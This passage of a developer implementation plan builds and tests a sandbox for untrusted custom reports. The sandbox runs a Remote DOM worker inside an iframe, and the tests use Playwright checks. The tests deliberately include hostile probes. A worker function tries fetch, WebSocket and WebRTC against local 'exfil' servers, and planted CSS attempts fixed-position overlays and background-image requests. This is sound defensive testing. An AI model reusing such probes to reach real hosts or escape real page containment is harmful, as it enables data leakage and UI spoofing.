      worker.onerror = (error) => toApp({ type: 'error', message: error.message || 'worker error' });
      // Only a port the app sent (this message is from `parent`) is passed on; nothing else reaches the worker.
      const port = data.transport === 'port' ? event.ports[0] : undefined;
      if (port) {
        worker.postMessage({ type: 'connect', port }, [port]);
      } else {
        relaying = true;
        worker.onmessage = (message) => toApp({ type: 'rd', data: message.data });
        worker.postMessage({ type: 'connect' });
      }
    } else if (data.type === 'mount' && !started && data.mode === 'iframe' && typeof data.srcdoc === 'string') {
      report = document.createElement('iframe');
      report.setAttribute('sandbox', 'allow-scripts');
      report.setAttribute('title', 'Custom report');
      report.addEventListener('load', () => {
        loads++;
        if (loads === 1) {
          if (pending) relay(pending);
        } else if (alive) {
          alive = false;
          toApp({ type: 'stopped' });
        }
      });
      report.srcdoc = data.srcdoc;
      document.body.append(report);
    } else if (data.type === 'rd' && relaying) {
      worker.postMessage(data.data);
    } else if (data.type === 'issues') {
      pending = data;
      if (alive && loads === 1) relay(data);
    }
  });

  document.body.append(probe);
}

const frameScript = spikeFrame.toString().replace(/<\/script/gi, () => '<\\/script');

export const SPIKE_FRAME_HTML =
  '<!doctype html><meta charset="utf-8"><title>Custom report</title>' +
  '<style>html,body{margin:0;height:100%}body>iframe{display:block;width:100%;height:100%;border:0}</style>' +
  `<body><script>(${frameScript})(${REPORT_FRAME_PROBE_MS})</script>`;

export function serveSpikeFrame(variant, res) {
  res.writeHead(200, FRAME_HEADERS[variant]);
  res.end(SPIKE_FRAME_HTML);
}
```

- [ ] **Step 2: Write the warning helper and the adapters**

`spikes/remote-dom/host/warn.ts`:

```ts
const seen = new Set<string>();

/** Tells the report author what the host dropped. In production this goes to the report's console; here, the host's. */
export function warnReport(message: string): void {
  if (seen.has(message)) return;
  seen.add(message);
  console.warn(`[report] ${message}`);
}
```

`spikes/remote-dom/host/adapters/Button.tsx`:

```tsx
import type { ReactNode } from 'react';
import Button from '@atlaskit/button/new';

type Appearance = 'default' | 'primary' | 'subtle' | 'warning' | 'danger' | 'discovery';
const APPEARANCES = new Set<string>(['default', 'primary', 'subtle', 'warning', 'danger', 'discovery']);

// The report's callback is called with no arguments: React's event object can't cross the thread.
export function ButtonAdapter(props: { appearance?: string; onClick?: () => unknown; children?: ReactNode }) {
  const appearance = APPEARANCES.has(props.appearance ?? '') ? (props.appearance as Appearance) : 'default';
  return (
    <Button testId="report-button" appearance={appearance} onClick={() => void props.onClick?.()}>
      {props.children}
    </Button>
  );
}
```

`spikes/remote-dom/host/adapters/Lozenge.tsx`:

```tsx
import type { ReactNode } from 'react';
import Lozenge from '@atlaskit/lozenge';

type Appearance = 'default' | 'inprogress' | 'moved' | 'new' | 'removed' | 'success';
const APPEARANCES = new Set<string>(['default', 'inprogress', 'moved', 'new', 'removed', 'success']);

export function LozengeAdapter(props: { appearance?: string; children?: ReactNode }) {
  const appearance = APPEARANCES.has(props.appearance ?? '') ? (props.appearance as Appearance) : 'default';
  return (
    <Lozenge testId="report-lozenge" appearance={appearance}>
      {props.children}
    </Lozenge>
  );
}
```

`spikes/remote-dom/host/adapters/Div.tsx`:

```tsx
import type { ReactNode } from 'react';
import { sanitizeStyle } from '../sanitize-style';
import { warnReport } from '../warn';

const ALLOWED = new Set(['class', 'style', 'title', 'children']);

/** A plain `div`: allowlisted attributes only, and a sanitized `style`. */
export function DivAdapter(props: { class?: string; style?: string; title?: string; children?: ReactNode }) {
  for (const name of Object.keys(props)) if (!ALLOWED.has(name)) warnReport(`dropped <div> attribute ${name}`);
  const style = typeof props.style === 'string' ? sanitizeStyle(props.style, warnReport) : undefined;
  return (
    <div className={props.class} title={props.title} style={style}>
      {props.children}
    </div>
  );
}
```

`spikes/remote-dom/host/components.ts`:

```ts
import type { ComponentType } from 'react';
import { createRemoteComponentRenderer, type RemoteComponentRendererProps } from '@remote-dom/react/host';
import { ButtonAdapter } from './adapters/Button';
import { LozengeAdapter } from './adapters/Lozenge';
import { DivAdapter } from './adapters/Div';
import { warnReport } from './warn';

type Renderer = ComponentType<RemoteComponentRendererProps>;

function Dropped({ element }: RemoteComponentRendererProps) {
  warnReport(`dropped element <${element.element}>`);
  return null;
}

/** Remote DOM throws on an element with no renderer; this drops it with a warning instead. */
class AllowlistMap extends Map<string, Renderer> {
  get(name: string): Renderer {
    return super.get(name) ?? Dropped;
  }
}

export const components = new AllowlistMap([
  ['ui-button', createRemoteComponentRenderer(ButtonAdapter, { eventProps: { onClick: { event: 'click' } } })],
  ['ui-lozenge', createRemoteComponentRenderer(LozengeAdapter)],
  ['div', createRemoteComponentRenderer(DivAdapter)],
]);
```

- [ ] **Step 3: Write the mount helper**

`spikes/remote-dom/host/mount-frame.ts`:

```ts
import { Thread, ThreadMessagePort, type ThreadMessageTarget } from '@quilted/threads';
import { countLocalCandidates, PROBE_MS } from '../../../src/report-sdk/host/mount';
import { FRAME_ORIGIN, FRAME_PATHS } from '../config.mjs';
import type { WorkerApi } from '../report/worker';

export type FrameVariant = 'protected' | 'allowlist-only' | 'unprotected';
export type Transport = 'relay' | 'port';
export type MountRequest =
  | { mode: 'iframe'; srcdoc: string }
  | { mode: 'remote-dom-worker'; code: string; transport: Transport };

export interface MountedFrame {
  iframe: HTMLIFrameElement;
  /** Only for `remote-dom-worker`. */
  thread?: Thread<WorkerApi>;
  postIssues(issues: unknown[]): void;
}

/**
 * Frames the spike's `/report-frame`, waits for its WebRTC check as `mountReport` does, then mounts the report in
 * the requested mode. `unprotected` is the control run: its probe finds candidates, so the check is skipped there.
 */
export async function mountFrame(
  container: HTMLElement,
  variant: FrameVariant,
  request: MountRequest,
): Promise<MountedFrame> {
  const iframe = document.createElement('iframe');
  iframe.setAttribute('sandbox', 'allow-scripts');
  iframe.setAttribute('title', 'Custom report');
  iframe.style.cssText = request.mode === 'iframe' ? 'display:block;width:100%;height:300px;border:0' : 'display:none';
  iframe.src = FRAME_ORIGIN + FRAME_PATHS[variant];

  const probe = new Promise<{ candidates: number; error?: string }>((resolve) => {
    const onMessage = (event: MessageEvent) => {
      if (event.source !== iframe.contentWindow || event.data?.type !== 'probe') return;
      removeEventListener('message', onMessage);
      resolve(event.data);
    };
    addEventListener('message', onMessage);
  });
  container.append(iframe);

  const [frameProbe, control] = await Promise.all([probe, countLocalCandidates(PROBE_MS)]);
  if (variant !== 'unprotected' && (frameProbe.error || frameProbe.candidates !== 0 || control === 0)) {
    throw new Error(`frame probe failed: ${JSON.stringify({ frameProbe, control })}`);
  }

  const post = (message: unknown, transfer: Transferable[] = []) =>
    iframe.contentWindow!.postMessage(message, '*', transfer);
  const postIssues = (issues: unknown[]) => post({ type: 'issues', bridge: '1', issues });

  if (request.mode === 'iframe') {
    post({ type: 'mount', mode: 'iframe', srcdoc: request.srcdoc });
    return { iframe, postIssues };
  }
  if (request.transport === 'port') {
    const channel = new MessageChannel();
    post({ type: 'mount', mode: 'remote-dom-worker', code: request.code, transport: 'port' }, [channel.port2]);
    return { iframe, postIssues, thread: new ThreadMessagePort<WorkerApi>(channel.port1) };
  }
  post({ type: 'mount', mode: 'remote-dom-worker', code: request.code, transport: 'relay' });
  return { iframe, postIssues, thread: new Thread<WorkerApi>(relayTarget(iframe)) };
}

/** Transport A: Remote DOM's messages travel through the frame page wrapped as `{ type: 'rd', data }`. */
function relayTarget(iframe: HTMLIFrameElement): ThreadMessageTarget {
  return {
    send: (message) => iframe.contentWindow!.postMessage({ type: 'rd', data: message }, '*'),
    listen: (listener, { signal }) =>
      addEventListener(
        'message',
        (event) => {
          if (event.source === iframe.contentWindow && event.data?.type === 'rd') listener(event.data.data);
        },
        { signal },
      ),
  };
}
```

- [ ] **Step 4: Write the host page**

`spikes/remote-dom/host/index.html`:

```html
<!doctype html>
<html>
  <head>
    <meta charset="utf-8" />
    <title>Remote DOM spike</title>
    <style>
      /* Keeps whatever the report draws inside its box: fixed descendants are clipped to it. */
      #report {
        contain: paint;
        overflow: clip;
        isolation: isolate;
        min-height: 200px;
        margin: 16px;
        border: 1px solid #ddd;
      }
    </style>
  </head>
  <body>
    <h1>Remote DOM spike host</h1>
    <div id="report"></div>
    <script type="module" src="./main.tsx"></script>
  </body>
</html>
```

`spikes/remote-dom/host/main.tsx`:

```tsx
import { createRoot } from 'react-dom/client';
import { RemoteReceiver, RemoteRootRenderer } from '@remote-dom/react/host';
import reportCode from '../dist/report-worker.js?raw';
import exampleReport from '../../../spec/045-vibe-coded-reports/examples/report.html?raw';
import { buildReportDocument } from '../../../src/report-sdk/host/document';
import { components } from './components';
import { mountFrame, type FrameVariant, type Transport } from './mount-frame';

interface SpikeState {
  status: 'loading' | 'ready' | 'error';
  error?: string;
}

declare global {
  interface Window {
    spike: SpikeState;
  }
}

const IFRAME_ISSUES = [
  { key: 'IMP-1', fields: { Summary: 'One' } },
  { key: 'IMP-2', fields: { Summary: 'Two' } },
  { key: 'IMP-3', fields: { Summary: 'Three' } },
];

const params = new URLSearchParams(location.search);
const mode = params.get('mode') ?? 'remote-dom-worker';
const transport = (params.get('transport') ?? 'relay') as Transport;
const variant = (params.get('frame') ?? 'protected') as FrameVariant;

window.spike = { status: 'loading' };
const fail = (message: string) => Object.assign(window.spike, { status: 'error', error: message });
addEventListener('message', (event) => {
  if (event.data?.type === 'error') fail(`frame: ${event.data.message}`);
});

async function main() {
  const container = document.getElementById('report')!;
  if (mode === 'iframe') {
    const frame = await mountFrame(container, variant, { mode: 'iframe', srcdoc: buildReportDocument(exampleReport) });
    frame.postIssues(IFRAME_ISSUES);
    window.spike.status = 'ready';
    return;
  }
  const receiver = new RemoteReceiver();
  createRoot(container).render(<RemoteRootRenderer receiver={receiver} components={components} />);
  const { thread } = await mountFrame(container, variant, { mode: 'remote-dom-worker', code: reportCode, transport });
  await thread!.imports.render(receiver.connection);
  window.spike.status = 'ready';
}

main().catch((error) => fail(String(error)));
```

- [ ] **Step 5: Write the host build config and the build script**

`spikes/remote-dom/vite.host.config.ts`:

```ts
import { defineConfig, type Plugin } from 'vite';
import react from '@vitejs/plugin-react';
import { fileURLToPath } from 'url';
import { FRAME_PATHS, HOST_PORT } from './config.mjs';
import { serveSpikeFrame } from './frame.mjs';

const here = (path: string) => fileURLToPath(new URL(path, import.meta.url));

const framePages = (): Plugin => ({
  name: 'spike-frame-pages',
  configurePreviewServer(server) {
    server.middlewares.use((req, res, next) => {
      const variant = Object.entries(FRAME_PATHS).find(([, path]) => req.url === path)?.[0];
      if (variant) return serveSpikeFrame(variant, res);
      next();
    });
  },
});

// Served built (`vite preview`) so React runs in production mode and no dev-server socket muddies the network checks.
export default defineConfig({
  root: here('./host'),
  publicDir: false,
  plugins: [react(), framePages()],
  build: { outDir: here('./dist/host'), emptyOutDir: true },
  // Every interface: the page is `localhost`, the frame page `127.0.0.1`.
  preview: { port: HOST_PORT, strictPort: true, host: true },
});
```

`spikes/remote-dom/build.mjs`:

```js
import { build } from 'vite';
import { fileURLToPath } from 'url';

const here = (path) => fileURLToPath(new URL(path, import.meta.url));

// The host inlines the report bundle (`?raw`), so the report is built first.
await build({ configFile: here('./vite.report.config.ts') });
await build({ configFile: here('./vite.host.config.ts') });
```

Run: `node spikes/remote-dom/build.mjs`
Expected: both builds succeed; `spikes/remote-dom/dist/host/index.html` exists. If the host build fails with
"process is not defined" at runtime later, add `define: { 'process.env.CI': 'false' }` to the host config (the root
config needs it for some Atlaskit packages).

- [ ] **Step 6: Write the check script with checks 1–2**

`spikes/remote-dom/check.mjs`:

```js
// Runs the Remote DOM spike's checks in stable Chrome (spec/045 remote-dom-worker/spike.md). Build first:
// `node spikes/remote-dom/build.mjs`. `--serve` keeps the servers running for manual viewing instead.
import { chromium } from 'playwright';
import { preview } from 'vite';
import http from 'node:http';
import net from 'node:net';
import { fileURLToPath } from 'node:url';
import { EXFIL_HTTP_PORT, EXFIL_TCP_PORT, HOST_PORT } from './config.mjs';

const hits = { http: [], tcp: 0 };
const resetHits = () => {
  hits.http = [];
  hits.tcp = 0;
};
const exfilHttp = http
  .createServer((req, res) => {
    hits.http.push(req.url);
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.end('ok');
  })
  .listen(EXFIL_HTTP_PORT);
const exfilTcp = net
  .createServer((socket) => {
    hits.tcp++;
    socket.destroy();
  })
  .listen(EXFIL_TCP_PORT);
const server = await preview({ configFile: fileURLToPath(new URL('./vite.host.config.ts', import.meta.url)) });

if (process.argv.includes('--serve')) {
  console.log(`Serving http://localhost:${HOST_PORT}/?mode=remote-dom-worker&transport=relay (Ctrl-C to stop)`);
  await new Promise(() => {});
}

const browser = await chromium.launch({ channel: 'chrome', headless: process.env.HEADED !== '1' });
console.log(`browser: chrome ${browser.version()}\n`);

const results = [];
function record(name, pass, detail = '') {
  results.push({ name, pass, detail });
  console.log(`${pass ? 'PASS' : 'FAIL'} ${name}${detail ? ` — ${detail}` : ''}`);
}

async function openHost(query) {
  const page = await browser.newPage();
  const warnings = [];
  page.on('console', (message) => {
    if (message.type() === 'warning') warnings.push(message.text());
    if (message.type() === 'error') console.log(`  console error: ${message.text()}`);
  });
  page.on('pageerror', (error) => console.log(`  page error: ${error.message}`));
  await page.goto(`http://localhost:${HOST_PORT}/?${query}`);
  await page
    .waitForFunction(() => window.spike?.status !== 'loading', null, { timeout: 20_000 })
    .catch(() => console.log('  timed out waiting for the host'));
  const { status, error } = await page.evaluate(() => ({ status: window.spike?.status, error: window.spike?.error }));
  return { page, warnings, status, error };
}

const lozengeCount = (page, count) =>
  page
    .waitForFunction((n) => document.querySelectorAll('[data-testid="report-lozenge"]').length === n, count, {
      timeout: 5_000,
    })
    .then(
      () => true,
      () => false,
    );

async function checkWorkerMode(transport, variant) {
  const label = `[${transport}, ${variant}]`;
  resetHits();
  const { page, warnings, status, error } = await openHost(
    `mode=remote-dom-worker&transport=${transport}&frame=${variant}`,
  );
  if (status !== 'ready') {
    record(`${label} mounts`, false, error ?? status);
    await page.close();
    return;
  }

  // 1. Real Atlaskit in the host page; `page.getByTestId` doesn't look inside frames.
  await lozengeCount(page, 10);
  const count = await page.getByTestId('report-lozenge').count();
  record(`${label} 1. renders as Atlaskit in the app page`, count === 10, `${count} lozenges`);

  // 2. A host click reaches the report's state, and the re-render comes back.
  const button = page.getByTestId('report-button');
  await button.click();
  const filtered = await lozengeCount(page, 3);
  const texts = await page.getByTestId('report-lozenge').allTextContents();
  const labelAfter = await button.textContent();
  record(
    `${label} 2. click filters to blocked`,
    filtered && texts.every((text) => /blocked/i.test(text)) && /show all/i.test(labelAfter ?? ''),
    `${texts.length} lozenges, button "${labelAfter}"`,
  );
  await button.click();
  record(`${label} 2. second click restores`, await lozengeCount(page, 10));

  // Later tasks add checks 3 and 4 here, with `page`, `warnings` and `label` in scope.

  await page.close();
}

await checkWorkerMode('relay', 'protected');
await checkWorkerMode('port', 'protected');

await browser.close();
await server.close();
exfilHttp.close();
exfilTcp.close();
const failed = results.filter((result) => !result.pass);
console.log(`\n${results.length - failed.length}/${results.length} passed`);
process.exit(failed.length ? 1 : 0);
```

- [ ] **Step 7: Run the checks**

Run: `node spikes/remote-dom/build.mjs && node spikes/remote-dom/check.mjs`
Expected (6 lines, then `6/6 passed`):

```
PASS [relay, protected] 1. renders as Atlaskit in the app page — 10 lozenges
PASS [relay, protected] 2. click filters to blocked — 3 lozenges, button "Show all"
PASS [relay, protected] 2. second click restores
PASS [port, protected] 1. renders as Atlaskit in the app page — 10 lozenges
…
```

If a transport fails, use superpowers:systematic-debugging. Useful probes: `HEADED=1 node spikes/remote-dom/check.mjs`,
or `node spikes/remote-dom/check.mjs --serve` and open the URL in Chrome with DevTools (the worker shows under
Sources → Threads). Note what it took to make each transport work; it goes in the Findings.

- [ ] **Step 8: Write the README**

`spikes/remote-dom/README.md`:

````markdown
# Remote DOM worker spike (spec/045)

Throwaway. Design: [spec/045-vibe-coded-reports/remote-dom-worker/spike.md](../../spec/045-vibe-coded-reports/remote-dom-worker/spike.md).
Needs stable Google Chrome 158+.

```sh
node spikes/remote-dom/build.mjs          # report bundle, then host page
node spikes/remote-dom/check.mjs          # every check + measurements; exits 1 on a failure
HEADED=1 node spikes/remote-dom/check.mjs # watch it
node spikes/remote-dom/check.mjs --serve  # serve only, for manual viewing
npx vitest run --config spikes/remote-dom/vitest.config.ts  # unit tests
```

Host query: `mode=remote-dom-worker|iframe`, `transport=relay|port`, `frame=protected|allowlist-only|unprotected`.
````

- [ ] **Step 9: Commit**

```bash
git add spikes/remote-dom
git commit -m "spike/045 remote-dom: frame page with modes, Atlaskit host, render + click round trip

Co-authored-by: Copilot <223556219+Copilot@users.noreply.github.com>"
```

---

### Task 5: Check 3 — hostile styles and elements are dropped

The report already renders the hostile `div` and `img` (Task 3), and the host already sanitizes and drops (Task 4).
This task proves it in the browser.

**Files:**

- Modify: `spikes/remote-dom/check.mjs` (inside `checkWorkerMode`, at the "Later tasks add checks" comment)

**Interfaces:**

- Consumes: `checkWorkerMode` locals `page`, `warnings`, `label`; `hits`; the `bad-style` and `bad-var` titles
  (Task 3); the `[report] …` warnings (Task 4); `#report`'s `contain: paint` (Task 4, `host/index.html`).

- [ ] **Step 1: Add check 3**

Replace `// Later tasks add checks 3 and 4 here, with \`page\`, \`warnings\` and \`label\` in scope.` with:

```js
// 3. The hostile div keeps no fixed position or background image, the img is gone, and nothing was requested.
const css = await page.locator('#report [title="bad-style"]').evaluate((element) => ({
  position: getComputedStyle(element).position,
  image: getComputedStyle(element).backgroundImage,
}));
const images = await page.locator('#report img').count();
record(
  `${label} 3. hostile style and img dropped`,
  css.position !== 'fixed' && css.image === 'none' && images === 0,
  `${JSON.stringify(css)}, ${images} img`,
);
const warned = (text) => warnings.some((warning) => warning.startsWith('[report]') && warning.includes(text));
record(
  `${label} 3. each drop warned`,
  warned('position: fixed') && warned('background-image') && warned('<img>'),
  warnings.filter((warning) => warning.startsWith('[report]')).join(' | '),
);
record(`${label} 3. host page made no request to the exfil server`, hits.http.length === 0, hits.http.join(', '));

// The `var()` bypass found in review is dropped by the filter too.
const varPosition = await page
  .locator('#report [title="bad-var"]')
  .evaluate((element) => getComputedStyle(element).position);
record(
  `${label} 3. var() resolving to fixed is dropped`,
  varPosition !== 'fixed' && warned('position: var(--x, fixed)'),
  varPosition,
);

// `contain: paint` on #report is the main defense: even a fixed element that got past the filter stays in the
// report's box. Planted directly by the host, so this tests the container, not the filter.
const containment = await page.evaluate(() => {
  const container = document.getElementById('report');
  const planted = document.createElement('div');
  planted.style.cssText = 'position: fixed; inset: 0; z-index: 99999';
  container.append(planted);
  const box = planted.getBoundingClientRect();
  const frame = container.getBoundingClientRect();
  planted.remove();
  return {
    inside: box.top >= frame.top && box.left >= frame.left && box.right <= frame.right && box.bottom <= frame.bottom,
    box: [box.top, box.left, box.width, box.height].map(Math.round),
    viewport: [innerWidth, innerHeight],
  };
});
record(
  `${label} 3. contain: paint keeps a fixed element in the report's box`,
  containment.inside,
  JSON.stringify(containment),
);

// Check 4 goes here.
```

- [ ] **Step 2: Run the checks**

Run: `node spikes/remote-dom/build.mjs && node spikes/remote-dom/check.mjs`
Expected: the six earlier lines plus, for each transport,
`PASS … 3. hostile style and img dropped — {"position":"static","image":"none"}, 0 img`,
`PASS … 3. each drop warned`, `PASS … 3. host page made no request to the exfil server`,
`PASS … 3. var() resolving to fixed is dropped — static`,
`PASS … 3. contain: paint keeps a fixed element in the report's box`; `16/16 passed`.

- [ ] **Step 3: Commit**

```bash
git add spikes/remote-dom/check.mjs
git commit -m "spike/045 remote-dom: check that hostile styles and elements are dropped

Co-authored-by: Copilot <223556219+Copilot@users.noreply.github.com>"
```

---

### Task 6: Check 4 — the worker has no network

The question the spike must answer: is a worker started by `/report-frame` itself (no second iframe) still under
`Connection-Allowlist`? The `allowlist-only` variant drops the CSP so only the header can block; `unprotected` is
the control that must leak.

**Files:**

- Modify: `spikes/remote-dom/report/worker.tsx`, `spikes/remote-dom/host/main.tsx`, `spikes/remote-dom/check.mjs`

**Interfaces:**

- Consumes: `EXFIL_HTTP`, `EXFIL_WS` (`config.mjs`); `thread` from `mountFrame` (Task 4).
- Produces: `WorkerApi.probeNetwork(urls: { httpUrl: string; wsUrl: string }): Promise<NetworkProbe>` with
  `interface NetworkProbe { fetch: string; webSocket: string; rtcPeerConnection: string }`;
  `window.spike.probeNetwork?: () => Promise<NetworkProbe>`.

- [ ] **Step 1: Add `probeNetwork` to the worker**

In `spikes/remote-dom/report/worker.tsx`, replace the `WorkerApi` interface with:

```ts
export interface NetworkProbe {
  fetch: string;
  webSocket: string;
  rtcPeerConnection: string;
}

export interface WorkerApi {
  render(connection: RemoteConnection): Promise<void>;
  /** Stands in for hostile report code: tries every network path a worker has. */
  probeNetwork(urls: { httpUrl: string; wsUrl: string }): Promise<NetworkProbe>;
}
```

and add to the `api` object, after `render`:

```ts
  async probeNetwork({ httpUrl, wsUrl }) {
    const fetchResult = await fetch(httpUrl).then(
      () => 'sent',
      (error: Error) => `blocked (${error.name})`,
    );
    const webSocket = await new Promise<string>((resolve) => {
      try {
        const socket = new WebSocket(wsUrl);
        socket.onopen = () => resolve('open');
        socket.onerror = () => resolve('error');
        setTimeout(() => resolve('no answer'), 1500);
      } catch (error) {
        resolve(`threw (${(error as Error).name})`);
      }
    });
    return {
      fetch: fetchResult,
      webSocket,
      rtcPeerConnection: typeof (globalThis as { RTCPeerConnection?: unknown }).RTCPeerConnection,
    };
  },
```

- [ ] **Step 2: Expose it on the host**

In `spikes/remote-dom/host/main.tsx`:

1. Add `import { EXFIL_HTTP, EXFIL_WS } from '../config.mjs';` and `import type { NetworkProbe } from '../report/worker';`.
2. Add `probeNetwork?: () => Promise<NetworkProbe>;` to `SpikeState`.
3. Replace the last two lines of `main()` (`await thread!.imports.render(…)` and `window.spike.status = 'ready';`) with:

```ts
await thread!.imports.render(receiver.connection);
window.spike.probeNetwork = () =>
  thread!.imports.probeNetwork({ httpUrl: `${EXFIL_HTTP}/worker-fetch`, wsUrl: EXFIL_WS });
window.spike.status = 'ready';
```

- [ ] **Step 3: Add check 4 and the extra variants**

In `spikes/remote-dom/check.mjs`, replace `  // Check 4 goes here.` with:

```js
// 4. Hostile code in the worker tries fetch, WebSocket and WebRTC. The control variant must get through.
resetHits();
const probe = await page.evaluate(() => window.spike.probeNetwork());
await page.waitForTimeout(500);
const wire = `http ${hits.http.length}, tcp ${hits.tcp}; ${JSON.stringify(probe)}`;
if (variant === 'unprotected') {
  record(`${label} 4. control: the worker reaches the network`, hits.http.length > 0 && hits.tcp > 0, wire);
} else {
  record(
    `${label} 4. the worker has no network`,
    hits.http.length === 0 &&
      hits.tcp === 0 &&
      probe.fetch.startsWith('blocked') &&
      probe.webSocket !== 'open' &&
      probe.rtcPeerConnection === 'undefined',
    wire,
  );
}
```

and after `await checkWorkerMode('port', 'protected');` add:

```js
await checkWorkerMode('relay', 'allowlist-only');
await checkWorkerMode('relay', 'unprotected');
```

- [ ] **Step 4: Run the checks**

Run: `node spikes/remote-dom/build.mjs && node spikes/remote-dom/check.mjs`
Expected: `4. the worker has no network — http 0, tcp 0; {"fetch":"blocked (TypeError)",…,"rtcPeerConnection":"undefined"}`
for `protected` (both transports) and `allowlist-only`; `4. control: the worker reaches the network — http 1, tcp 1 …`
for `unprotected`. If `allowlist-only` leaks, that is a key finding (the header doesn't cover a worker started by the
frame page); record it, don't work around it.

- [ ] **Step 5: Commit**

```bash
git add spikes/remote-dom/report/worker.tsx spikes/remote-dom/host/main.tsx spikes/remote-dom/check.mjs
git commit -m "spike/045 remote-dom: check that the worker has no network under Connection-Allowlist

Co-authored-by: Copilot <223556219+Copilot@users.noreply.github.com>"
```

---

### Task 7: Check 5 — iframe mode still works from the same frame page

**Files:**

- Modify: `spikes/remote-dom/check.mjs`

**Interfaces:**

- Consumes: `openHost`, `record` (Task 4); host `mode=iframe` path, which mounts
  `spec/045-vibe-coded-reports/examples/report.html` and posts 3 issues (Task 4).

- [ ] **Step 1: Add check 5**

In `spikes/remote-dom/check.mjs`, after `await checkWorkerMode('relay', 'unprotected');` add:

```js
// 5. Today's mode, through the same frame page: report.html runs and draws in a srcdoc frame inside it.
{
  const { page, status, error } = await openHost('mode=iframe&frame=protected');
  const report = page.frameLocator('iframe').frameLocator('iframe[title="Custom report"]');
  const shown = await report
    .getByText('3 issue(s)')
    .waitFor({ timeout: 10_000 })
    .then(
      () => true,
      () => false,
    );
  record('[iframe, protected] 5. iframe mode renders example report.html', status === 'ready' && shown, error ?? '');
  await page.close();
}
```

- [ ] **Step 2: Run the checks**

Run: `node spikes/remote-dom/check.mjs` (no rebuild needed: only `check.mjs` changed)
Expected: `PASS [iframe, protected] 5. iframe mode renders example report.html`; everything else still passes.

- [ ] **Step 3: Commit**

```bash
git add spikes/remote-dom/check.mjs
git commit -m "spike/045 remote-dom: check that iframe mode still works from the same frame page

Co-authored-by: Copilot <223556219+Copilot@users.noreply.github.com>"
```

---

### Task 8: Measurements and Findings

**Files:**

- Modify: `spikes/remote-dom/check.mjs`
- Modify: `spec/045-vibe-coded-reports/remote-dom-worker/spike.md` (append `## Findings`)

**Interfaces:**

- Consumes: `openHost` (Task 4); `dist/report-worker.js` (Task 3); adapter files (Task 4).

- [ ] **Step 1: Add the measurements**

In `spikes/remote-dom/check.mjs`, add `import { readFileSync } from 'node:fs';` and
`import { gzipSync } from 'node:zlib';` to the imports, and after the check-5 block add:

```js
// Measurements (not pass/fail).
const fileUrl = (path) => new URL(path, import.meta.url);
const bundle = readFileSync(fileUrl('./dist/report-worker.js'));
console.log(
  `\nworker bundle: ${(bundle.length / 1024).toFixed(1)} kB, ${(gzipSync(bundle).length / 1024).toFixed(1)} kB gzipped`,
);

const lines = (path) => readFileSync(fileUrl(path), 'utf8').trimEnd().split('\n').length;
console.log(
  `lines: kit (both remote elements + wrappers) ${lines('./report/kit.ts')}, ` +
    `Button ${lines('./host/adapters/Button.tsx')}, Lozenge ${lines('./host/adapters/Lozenge.tsx')}, ` +
    `Div ${lines('./host/adapters/Div.tsx')} + sanitizer ${lines('./host/sanitize-style.ts')}`,
);

for (const transport of ['relay', 'port']) {
  const { page, status } = await openHost(`mode=remote-dom-worker&transport=${transport}&frame=protected`);
  if (status !== 'ready') continue;
  await page.getByTestId('report-lozenge').first().waitFor();
  // From the host click to the re-rendered lozenges in the DOM: host → frame → worker → React → back.
  const median = await page.evaluate(async () => {
    const container = document.getElementById('report');
    const button = document.querySelector('[data-testid="report-button"]');
    const count = () => container.querySelectorAll('[data-testid="report-lozenge"]').length;
    const times = [];
    for (let i = 0; i < 20; i++) {
      const before = count();
      const start = performance.now();
      await new Promise((resolve) => {
        const observer = new MutationObserver(() => {
          if (count() !== before) {
            observer.disconnect();
            resolve();
          }
        });
        observer.observe(container, { childList: true, subtree: true });
        button.click();
      });
      times.push(performance.now() - start);
    }
    times.sort((a, b) => a - b);
    return times[10];
  });
  console.log(`click-to-render median (${transport}): ${median.toFixed(1)} ms over 20 clicks`);
  await page.close();
}
```

- [ ] **Step 2: Run everything**

Run: `npx vitest run --config spikes/remote-dom/vitest.config.ts && node spikes/remote-dom/build.mjs && node spikes/remote-dom/check.mjs`
Expected: unit tests pass (13 tests); every check line PASS (or a FAIL you have investigated and are recording as a
finding); then the bundle size, line counts and two latency lines.

- [ ] **Step 3: Write the Findings**

Append to `spec/045-vibe-coded-reports/remote-dom-worker/spike.md`, filling each bullet from the run in Step 2 and
from what you had to change along the way:

```markdown
## Findings (<date>, Chrome <version>)

**Recommendation:** go / no-go — one or two sentences on why.

1. **Bridge.** Relay: works / doesn't — what it needed. Port: works / doesn't — what it needed. Preferred transport
   and why.
2. **No network without the second iframe.** `protected`: … `allowlist-only`: … `unprotected` (control): …
3. **Both modes side by side.** iframe mode from the same frame page: …
4. **Cost.** Worker bundle … kB (… kB gzipped). Click-to-render median: relay … ms, port … ms. Lines: kit …,
   Button …, Lozenge …, Div … + sanitizer ….

**Surprises and workarounds:** `element.style` shim (Remote DOM's polyfill has none; plain elements are `Element`, not
`HTMLElement`); unknown elements throw in the host renderer (allowlist map); adapters call callbacks without the
React event; plus anything found during the run.

**Next:** sanitizer attack suite (remote-dom-rendering.md § Proving it, step 2), then a production design covering
the follow-ups above.
```

- [ ] **Step 4: Commit**

```bash
git add spikes/remote-dom/check.mjs spec/045-vibe-coded-reports/remote-dom-worker/spike.md
git commit -m "spike/045 remote-dom: measurements and findings

Co-authored-by: Copilot <223556219+Copilot@users.noreply.github.com>"
```
